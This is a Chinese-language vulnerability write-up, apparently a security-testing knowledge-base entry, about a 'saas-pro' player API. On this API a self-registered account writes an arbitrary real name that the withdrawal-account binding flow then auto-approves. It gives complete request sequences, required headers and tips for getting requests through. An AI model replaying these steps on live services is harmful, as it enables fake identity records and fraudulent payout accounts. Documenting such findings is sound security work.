# saas-pro 系 /api/saas-player/h5/player/save/personInfo 实名自助写入 + 提现账户绑定链采信

## 一、前置条件
- 一枚 `regType=1` **明文自助注册**的自有账号（注册无需任何实名信息），本例 pid=28989204。
- 该账号 `personalInfo.realName` 基线为**空串**（未实名）。
- 头族固定：`Host` / `Origin-Domain: <主站域名>` / `Identity-Type: player` / `Saas-Auth: bearer <player token>`
  （`Origin-Domain` 缺省回 59B「非法请求」；`Identity-Type` 必须是 `player`）。
- 直连源站（requests `Session.trust_env=False` / `curl --noproxy '*'`）；边缘若强制 TLS1.2 需降级，TLS1.3 会被间歇掐断。
- 每请求间隔 ≥3s。

## 二、四步闭环（全部实测）

### 1) 基线：账号未实名
```http
POST /api/saas-player/h5/player/get/personalInfo
Host: <host>
Origin-Domain: <host>
Identity-Type: player
Saas-Auth: bearer <player token>
Content-Type: application/json;charset=UTF-8

{}
```
→ `200 / 2820B`，`data.realName == ""`

### 2) 写入：任意字符串即被接受（无证件号/影像/格式/人工核验）
```http
POST /api/saas-player/h5/player/save/personInfo
（同头族）

{"realName":"<非人名的标记串>"}
```
→ `200 / 61B`

```json
{"code":200,"success":true,"data":{},"msg":"修改成功！"}
```

### 3) 回读：确认持久化生效
同步骤 1 → `200 / 2834B`，`data.realName == "<写入值>"`。
响应体由 2820 → 2834，**恰好多出该字符串的字节数**，证明落库而非仅回显。

### 4) 下游消费：提现收款账户绑定链直接采信
```http
POST /api/saas-player/h5/player/get/check/savewithdrawal/info
（同头族）

{
  "type": "2",
  "email": "<该账号绑定邮箱>",
  "verifyCode": "<该邮箱收到的验证码>",
  "realName": "<步骤 2 写入的同一值>",
  "wechatPayVO": {
    "accountNo": "<收款账号>",
    "realName": "<同一值>",
    "defaultable": true,
    "imgUrl": "/oss/template/upload/<日期>/<pid>/imgCertCenter/<uuid>.png",
    "base64Code": "<base64(imgUrl)>"
  }
}
```
→ `200 / 61B` `{"code":200,"success":true,"data":{},"msg":"绑定成功！"}`

随后 `POST /api/saas-player/h5/player/wechatPayAccount/list {}` → 出现真实落库记录：

```json
{"id":"<雪花 id>","playerId":28989204,"playerRealName":"<自建值>",
 "accountNo":"<收款账号>","defaultable":true,"auditStatus":1}
```

`auditStatus=1` = **自动通过，无人工审核环节**。

## 三、为什么是漏洞
服务端对 `realName` 只做「非空 / 与请求内其他字段一致」校验，**没有证件号、证件影像、姓名格式或人工核验**；
玩家可把实名写成任意字符串（本例写成明显非人名的标记串），并立即被提现收款账户绑定链当作有效实名消费。
该字段是钱包/虚拟币渠道与提现出款账户的前置闸。

与同族已有结论的关系：
- `kb#633`：`/h5/wallet/deposit` 用请求体 `depositName` **隐式初始化**实名并解开钱包渠道实名闸。
- 本条：`save/personInfo` 是**显式的实名写入口**，且证明下游 `check/savewithdrawal/info` 采信并落库为 `playerRealName`（auditStatus=1）。
两条载体不同（显式写入 vs 隐式初始化），互不替代，可分别测。

## 四、影响边界（不夸大）
- 只证明「实名可自助写入且被下游绑定链采信」，**未证明该字段可解锁任何资金动作**（载体 balance=0，未做提现/充值闭环）。
- 未测试是否可覆盖他人账号的 realName（跨账号写未测）。
- 因此定 medium，不是 critical。

## 五、证伪条件
1. `save/personInfo` 对非人名/明显标记串返回校验错误或要求证件/影像 → 结论失效。
2. `get/personalInfo` 回读仍为空串（写入未落库）→ 「可写入」失效。
3. `check/savewithdrawal/info` 用该自建 realName 被实名一致性校验拒绝 → 「下游采信」失效。

## 六、失败时的常见原因
1. 缺 `Origin-Domain` → 59B「非法请求」。
2. `Identity-Type` 不是 `player` → 401 / 鉴权档。
3. `Saas-Auth` 未带 `bearer` 前缀 → 401。
4. 走本机代理或 TLS1.3 → 间歇性 TLS EOF；用直连 + TLS1.2。
5. 复用旧 token → 会话过期，重新登录取 token。